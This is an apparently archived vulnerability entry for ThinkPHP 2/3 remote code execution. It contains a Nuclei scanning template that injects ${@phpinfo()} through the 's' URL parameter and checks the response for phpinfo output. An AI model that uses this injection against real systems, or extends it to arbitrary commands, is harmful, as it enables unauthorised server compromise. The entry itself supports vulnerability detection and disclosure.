---
title: 'thinkphp-2-rce: ThinkPHP 2/3 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkPHP 2 3
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkphp/thinkphp-2-rce.yaml
biupoc_url: https://poc.biu.life/ti/CEsjtgh6Tn3GdMGoGy22S6aYDNG_v0fllfC3tESo8ntd4kyFasVsbyAfwbix5LCjz9jjwaBoi2Pu6sGi214vGFLs7WxrKAg2EQ
references:
- https://github.com/vulhub/vulhub/blob/master/thinkphp/2-rce/README.md
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-2-3-remote-code-execution_25846
- https://docs.escape.tech/documentation/platform/vulnerabilities/thinkphp_2_rce/
- https://github.com/vulhub/vulhub/tree/master/thinkphp/2-rce
- https://nvd.nist.gov/vuln/detail/CVE-2018-20062
- https://www.exploit-db.com/exploits/45978
- https://blog.thinkphp.cn/869075
- https://www.tenable.com/blog/thinkphp-remote-code-execution-vulnerability-used-to-deploy-variety-of-malware-cve-2018-20062
- https://zhuanlan.zhihu.com/p/261386327
- https://blog.csdn.net/2401_87057954/article/details/144212357
---

# thinkphp-2-rce: ThinkPHP 2/3 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CEsjtgh6Tn3GdMGoGy22S6aYDNG_v0fllfC3tESo8ntd4kyFasVsbyAfwbix5LCjz9jjwaBoi2Pu6sGi214vGFLs7WxrKAg2EQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP 2 3
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkPHP 2.x and 3.0 in Lite mode are susceptible to remote code execution via the s parameter. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: thinkphp-2-rce

info:
  name: ThinkPHP 2/3 - Remote Code Execution
  author: dr_set
  severity: critical
  description: ThinkPHP 2.x and 3.0 in Lite mode are susceptible to remote code execution via the s parameter. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://github.com/vulhub/vulhub/tree/0a0bc719f9a9ad5b27854e92bc4dfa17deea25b4/thinkphp/2-rce
  classification:
    cwe-id: CWE-95
  metadata:
    max-request: 1
  tags: thinkphp,rce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?s=/index/index/name/$%7B@phpinfo()%7D"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "PHP Extension"
          - "PHP Version"
          - "ThinkPHP"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022005d340ef198bfb583bd4f7b2e1b7697bd23b29a08f8038acf1896e4b6ab8556a022029cddea6efc2c3c12bf607d91c0d67606c44943ac3b4def0c18df931051bba1a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_thinkphp-2-rce-thinkphp-2-3-remote-code-execution.yaml`](../../pocs/2025/2025_thinkphp-2-rce-thinkphp-2-3-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkphp/thinkphp-2-rce.yaml
- https://github.com/vulhub/vulhub/blob/master/thinkphp/2-rce/README.md
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-2-3-remote-code-execution_25846
- https://docs.escape.tech/documentation/platform/vulnerabilities/thinkphp_2_rce/
- https://github.com/vulhub/vulhub/tree/master/thinkphp/2-rce
- https://nvd.nist.gov/vuln/detail/CVE-2018-20062
- https://www.exploit-db.com/exploits/45978
- https://blog.thinkphp.cn/869075
- https://www.tenable.com/blog/thinkphp-remote-code-execution-vulnerability-used-to-deploy-variety-of-malware-cve-2018-20062
- https://zhuanlan.zhihu.com/p/261386327
- https://blog.csdn.net/2401_87057954/article/details/144212357
